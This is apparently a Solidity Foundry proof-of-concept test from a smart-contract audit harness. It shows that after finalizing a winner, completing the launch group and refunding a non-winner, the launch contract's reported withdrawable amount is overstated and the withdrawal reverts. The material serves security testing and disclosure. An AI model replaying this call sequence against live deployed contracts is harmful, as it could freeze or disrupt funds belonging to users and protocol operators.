// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Types.sol";

contract Exploit_455_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _attacker(testWithdrawalAddress);
        _protocol(address(launch));

        _setupLaunchGroup();

        bytes32 id1 = keccak256("p1");
        bytes32 id2 = keccak256("p2");
        _participateTwo(id1, id2);

        _finalize(id1);
        _complete();
        _refund(id2, bytes32(uint256(2)), user2);

        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        bool ok = _tryWithdraw(withdrawable);
        assertFalse(ok, "withdraw succeeded; no stale overstatement");
    }

    function _participateTwo(bytes32 id1, bytes32 id2) private {
        bytes32[] memory ids = new bytes32[](2);
        ids[0] = id1;
        ids[1] = id2;

        address[] memory users = new address[](2);
        users[0] = user1;
        users[1] = user2;

        _setupParticipations(ids, users);
    }

    function _finalize(bytes32 id) private {
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = id;

        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);
    }

    function _complete() private {
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }

    function _refund(bytes32 id, bytes32 userId, address user) private {
        ClaimRefundRequest memory req = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: id,
            userId: userId,
            userAddress: user,
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(user);
        launch.claimRefund(req, sig);
    }

    function _tryWithdraw(uint256 amount) private returns (bool) {
        vm.prank(testWithdrawalAddress);
        try launch.withdraw(address(currency), amount) {
            return true;
        } catch {
            return false;
        }
    }
}
